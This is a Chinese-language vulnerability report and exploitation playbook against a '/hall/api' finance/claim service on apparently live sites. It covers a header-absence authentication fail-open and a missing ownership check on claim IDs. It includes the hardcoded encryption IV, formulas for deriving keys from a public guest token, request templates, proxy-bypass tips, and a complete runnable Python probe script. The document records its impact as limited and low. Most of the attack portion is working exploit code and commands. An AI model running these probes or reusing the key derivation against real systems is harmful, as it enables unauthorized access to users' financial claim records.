# /hall/api finance/claim 族：X-Claim-Token 缺失 fail-open + claimDetail 的 claimId 无归属校验

> 两个独立实例、两条身份路径均已实证：
> - **零凭据档（siteCode 1386，finding#3378）**：不登录、不发 token 头、不发 X-Claim-Token，用公开 guest token 派生信封密钥即可直达 finance-center 查库分支。
> - **会员会话档（siteCode 1565，finding#1905）**：accountType=2 会话来派生 k2，同一 fail-open + claimId 无归属校验。
> 换站先重新确认 `claimSwitch` 与响应体长度（各实例文案/字节数不同），别照抄长度。

## 0. 适用面 / 指纹
- 前端 cocos / Vite SPA，接口前缀 `/hall/api/*`（Go 微服务网关）。**真叶子响应带 `X-Env-Go-Biz-*` 头**：本族为 `X-Env-Go-Biz-Finance-Center`、`X-Env-Go-Biz-Member-Center-V2`；打主站前端域会回 SPA 404/310B，是最大假阴性。
- chipher 信封：`AES-128-CBC / ZeroPadding`，`IV = 5421698523412578`，body = `base64(密文)`，`Content-Type: text/plain`，头 `x-data-mode: chipher`。
- claim 族的身份轴与主会话**解耦**：前端 `claimToken` / `claimLoginInfo` 存 `localStorage`，正常登录/三方登录成功会 `clearClaimLoginInfo` + `setClaimToken('')`。别假设"主会话有效 = claim 子系统有身份"。

## 1. 两条密钥派生路径（按手上有什么选一条）
| 档位 | 手上有的东西 | 派生 | 匿名性 |
|---|---|---|---|
| A 零凭据档 | 一个 `siteCode` | `gtoken` = `GET /hall/api/gohal/getSysInfo?siteCode=<n>&currency=CNY&language=zh&os_type=4` 的 `data.token`（公开静态、全站共享）→ `k1 = md5(gtoken + md5(gtoken))[2:18]` | **完全匿名**：token 头与 X-Claim-Token 都**整字段不发送** |
| B 会员会话档 | `session_key` + `uid`（accountType=2） | `k2 = md5(session_key + uid)[:16]` | 需一个正式会员会话（同族可零凭据自助开户量产） |

## 2. 请求头族（两档一致）
```
siteCode: <siteCode>
domain: <主站 domain 头值，取自站点配置 / /cocos/config_data.json>
platformType: 5
currency: CNY
language: zh
x-data-mode: chipher
Content-Type: text/plain
（A 档：不发 token；B 档：token: <session_key>）
（任何情况下都不要随手塞 X-Claim-Token —— 见步骤 1 的 B 组）
```
**必须直连**：`requests.Session().trust_env=False` 或 `curl --noproxy '*'`。平台/本机代理对该站点族常 TLS EOF，是最常见的假阴性来源。

## 3. 复现步骤与判据

### 步骤 1｜X-Claim-Token fail-open（本条核心，A/B 单变量）
A) **不带** `X-Claim-Token`：
```
POST /hall/api/finance/claim/claimDetail
body = enc({})
```
- 3565 实例：`200 / 64B` `{"errorCode":41050,"code":0,"msg":"申请ID不能为空"}` + `X-Env-Go-Biz-Finance-Center: 0`
- 1386 实例：`200 / 76B` 同文案 + 同一 `X-Env-Go-Biz-Finance-Center: 0`

B) 同一 action、**逐字节相同的 body**，仅新增任意伪造头：
```
X-Claim-Token: base64("fake-claim-token-1234")   # 任意非空值即可
```
期望：`200 / 99B` `{"time":0,"err_code":41000,"code":0,"msg":"Operaten Failed(error: <16hex>)","version":""}`，**无任何 X-Env 头**
⇒ 头一旦出现就校验；伪造值被网关层拒绝，未进入 handler。

**判定**：A（进 handler、带 X-Env）vs B（41000、无 X-Env），唯一变量 = 头的存在性 ⇒「出现即校验、缺失即 fail-open」。
**这是本族所有 claim 叶子测法的总开关：既不要以为必须带真票，也不要在探针里随手塞假票——塞了会得到 99B/41000 的假阴性。**

### 步骤 2｜claimDetail 的 claimId 无归属校验（类型矩阵）
```
POST /hall/api/finance/claim/claimDetail     （同头族，不带 X-Claim-Token）
```
| body | 1386 实测 | 1565 实测 | 含义 |
|---|---|---|---|
| `enc({})` | `200 / 76B`「申请ID不能为空」 | `200 / 64B` 同文案 | 字段名确认为 `claimId` |
| `enc({"claimId":999999999})`（number） | `200 / 97B`「解析包异常(error : <16hex>)」 | `200 / 87B` 同形 | 类型不匹配，未消费 body（**类型假阴性档**） |
| `enc({"claimId":"1"\|"2"\|"3"\|"10"\|"100"\|"1000"\|"100000"\|"999999999"})`（string） | 全部 `200 / 74B`「获取记录失败」，逐字节同形 | `200 / 62B` 同形 | **越过 DTO 门直达查库**；返回"记录不存在"语义而非"无权限/请登录" |

**判据**：`claimId` 的真实类型是 **JSON string**。string 档的「获取记录失败」是记录存在性 oracle，此前未见任何归属/角色门 —— 即 IDOR 读面前置条件成立。
⚠️ 用 number 一定回「解析包异常」，别据此判"参数校验很严"。

### 步骤 3｜阴性对照（排除统一伪造 200 / 通配放行；1386 实测）
| 请求 | 期望 | 说明 |
|---|---|---|
| `POST /hall/api/member/user/security/qaRnd<rand>`（未挂载 action） | `404 / 9B` `Not Found`，**无任何 x-env-* 头** | 未挂载 action 不会被伪造成 200 |
| `POST /hall/api/member/user/security/status`（同族真 handler） | `200 / 121B` `{"errorCode":41032006,"msg":"账号异常，请联系客服！(error : <16hex>)"}` + `X-Env-Go-Biz-Member-Center-V2: 0` | 真 handler 才带 X-Env |
| `GET /hall/api/member/user/security/claimLogin` | `404 / 9B` | 该 action 只挂 POST |

⇒ 200 与 404/9B 明确分叉，74B/97B 出自信封 + 真实 handler，不是统一拦截层。

### 步骤 4｜第二票据签发点 claimLogin 被统一结构预检挡死
```
POST /hall/api/member/user/security/claimLogin
```
- chipher `enc({})` / plain `{}` / 错误密钥密文 / 非 base64 乱码 / 空 body / k2、k3 派生键 / form-urlencoded / `?username=` query / 16 个候选 DTO 字段名 —— **全部逐字节同构**
- 1386：`200 / 74B` `{"errorCode":41032006,"code":2006,"msg":"参数异常"}`（**无字段级 required 文案**）
- 1565：`200 / 66B` 同码同文案

⇒ 信道无关的统一结构预检，不签发 claimToken，也不能用报错反推 DTO 字段名。想拿"真票"走 claimDetail 在该族走不通；但步骤 1 已证明 **claim 族根本不需要真票**。

### 步骤 5｜站点级理赔开关（判断这条线还值不值得投入）
```
GET /hall/api/lobby/finance/getSiteGuaranteeRule      （零凭据，明文）
```
1386 实测：`200 / 8014B` 明文，`data.claimSwitch=2`、`guaranteeAmount="0"`、`cancelMargin=1`（响应头 `X-Env-backcenter-biz-lobby` / `x-env-backcenter-biz-finance` / `X-Env-backcenter-gateway-external` 均 0）。
⇒ `claimSwitch=2` = 站点级取消担保（与同族 `applyClaim` 回「该站点已取消担保，不能再发起理赔申请」一致）。即便拿到 claimToken 也无案件可读 —— 这是本类 finding 往往只能定 low 的原因，也是"原理不通"而非"被防护拦截"的证据。

## 4. 判据速查（一屏）
- `claim/userInfo` 或 `claimDetail` 不带票 → **进 handler + `X-Env-Go-Biz-Finance-Center: 0`** = fail-open（阳性）
- 同 body 加任意 `X-Claim-Token` → **99B + err_code 41000 + 无 X-Env** = 网关层拒绝（不要在这档判死）
- `claimDetail` **string** claimId → 「获取记录失败」= 直达查库、无归属门
- `claimDetail` **number** claimId → 「解析包异常」= 类型假阴性
- 未挂载 action → **404 / 9B**（不是 200）
- `claimLogin` → 统一结构预检（1386: 74B / 1565: 66B，均 41032006），不发票
- `getSiteGuaranteeRule` → `claimSwitch=2` = 站点级硬关

## 5. 失败 / 假阴性常见原因
1. 打了主站前端域而不是同后端 api_domain → SPA 404/310B；判据只看响应头有没有 `X-Env-Go-Biz-*`。
2. 走了本机/平台代理 → TLS EOF、403、空回；`requests` 必须 `trust_env=False`。
3. 用了 guest 身份去测"需要归属"的叶 → 整族空模板，误判"无漏洞"；注意 A 档的匿名性来自**不发送任何身份头**，不是来自 guest 账号。
4. `claimId` 用了 JSON number → 「解析包异常」，误判"校验严"。
5. 探针里顺手带了 `X-Claim-Token` → 99B/41000 网关兜底，误判"需要有效票据"。
6. 对只挂 chipher 的叶用 plain 发 → 41050「解析包异常」。
7. 派生密钥取错：A 档是 `md5(gtoken+md5(gtoken))[2:18]`（**注意不是 [:16]**），B 档是 `md5(session_key+uid)[:16]`。

## 6. 影响边界（严格，不放大）
- **已证（两实例）**：claim 子系统第二票据门缺失即 fail-open（业务 handler 照常执行）；`claimDetail` 的 `claimId` 直达查库分支（string 档「获取记录失败」），无归属/角色前置门 ⇒ IDOR 读面前置面成立。1386 一档更进一步证明 **零账号零 Cookie、连 token 头都不发** 即可进入该分支。
- **未证**：读取他人理赔单。1386 档对 `"1"…"999999999"` 全为 `74B`「获取记录失败」（库中无记录），未取得任何他人案件明细/金额/绑定卡；1565 档自建号 `claimRecord`/`withdrawRecord` 全空。故为"访问控制前置面成立"，不是"已跨用户读取"。
- **无状态变更**：未构造合法理赔、未提交真实 claimId、无金额变动、无 PII。
- **危害定级 low**。若后续从消息面/后台导出/客服工单拿到任一真实 `claimId`，同一判据可直接升级为"跨用户读理赔单"。
- 1386 额外事实：`claimSwitch=2`（站点级理赔已关），该实例 claim 业务面本身不可兑现，进一步压低影响。

## 7. 探针脚本（hall_claim_probe.py，支持两档）
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""/hall/api finance/claim 族判据探针：X-Claim-Token 缺失 fail-open + claimDetail claimId 无归属校验
依赖: pip install pycryptodome requests
用法:
  # A 档 零凭据（只需 siteCode）
  python3 hall_claim_probe.py --host https://<api_domain> --site 1386 --mode guest --domain '<domain头值>'
  # B 档 会员会话
  python3 hall_claim_probe.py --host https://<api_domain> --site 1565 --mode member --token <session_key> --uid <uid> --domain '<domain头值>'
"""
import argparse, base64, hashlib, json, time, warnings
import requests
from Crypto.Cipher import AES

warnings.filterwarnings("ignore")
IV = b"5421698523412578"
HOST = ""
KEY = b""


def k_guest(gtoken):
    inner = hashlib.md5(str(gtoken).encode()).hexdigest()
    return hashlib.md5((str(gtoken) + inner).encode()).hexdigest()[2:18].encode()


def k_member(session_key, uid):
    return hashlib.md5((str(session_key) + str(uid)).encode()).hexdigest()[:16].encode()


def enc(obj):
    raw = json.dumps(obj, separators=(",", ":"), ensure_ascii=False).encode()
    if len(raw) % 16:                      # Go 侧 ZeroPadding
        raw += b"\x00" * (16 - len(raw) % 16)
    return base64.b64encode(AES.new(KEY, AES.MODE_CBC, IV).encrypt(raw)).decode()


def probe(sess, headers, path, obj, extra=None, mode="chipher"):
    h = dict(headers)
    h.update(extra or {})
    if mode == "chipher":
        h.update({"x-data-mode": "chipher", "Content-Type": "text/plain"})
        body = enc(obj)
    else:
        h.update({"x-data-mode": "plain", "Content-Type": "application/json"})
        body = json.dumps(obj, separators=(",", ":"))
    r = sess.post(HOST + path, data=body, headers=h, timeout=20, verify=False)
    envs = {k: v for k, v in r.headers.items() if k.lower().startswith("x-env")}
    print(f"\n== {path} mode={mode} extra={list((extra or {}).keys())}")
    print(f"HTTP {r.status_code} / {len(r.content)}B  X-Env={envs or 'NONE'}")
    print(r.text[:400])


def main():
    global KEY, HOST
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", required=True)
    ap.add_argument("--site", required=True)
    ap.add_argument("--mode", choices=["guest", "member"], default="guest")
    ap.add_argument("--token", default="", help="member 档：session_key")
    ap.add_argument("--uid", default="", help="member 档：uid")
    ap.add_argument("--domain", default="", help="domain 头值（取站点配置/cocos config_data.json）")
    ap.add_argument("--interval", type=float, default=2.6)
    a = ap.parse_args()

    HOST = a.host.rstrip("/")
    sess = requests.Session()
    sess.trust_env = False               # 必须直连
    sess.verify = False

    headers = {"siteCode": a.site, "domain": a.domain, "platformType": "5",
               "currency": "CNY", "language": "zh"}

    if a.mode == "guest":
        r = sess.get(f"{HOST}/hall/api/gohal/getSysInfo",
                     params={"siteCode": a.site, "currency": "CNY", "language": "zh", "os_type": 4},
                     headers=headers, timeout=20, verify=False)
        gtoken = r.json()["data"]["token"]
        print(f"[guest] gtoken={gtoken}")
        KEY = k_guest(gtoken)
    else:                                # member
        headers["token"] = a.token
        KEY = k_member(a.token, a.uid)

    fake = base64.b64encode(b"fake-claim-token-1234").decode()
    probes = [
        ("/hall/api/finance/claim/claimDetail", {}, None, "chipher"),
        ("/hall/api/finance/claim/claimDetail", {}, {"X-Claim-Token": fake}, "chipher"),
        ("/hall/api/finance/claim/claimDetail", {"claimId": 999999999}, None, "chipher"),
        ("/hall/api/finance/claim/claimDetail", {"claimId": "1"}, None, "chipher"),
        ("/hall/api/finance/claim/claimDetail", {"claimId": "999999999"}, None, "chipher"),
        ("/hall/api/member/user/security/claimLogin", {}, None, "chipher"),
        ("/hall/api/lobby/finance/getSiteGuaranteeRule", {}, None, "plain"),
    ]
    for path, obj, extra, mode in probes:
        probe(sess, headers, path, obj, extra, mode)
        time.sleep(a.interval)


if __name__ == "__main__":
    main()
```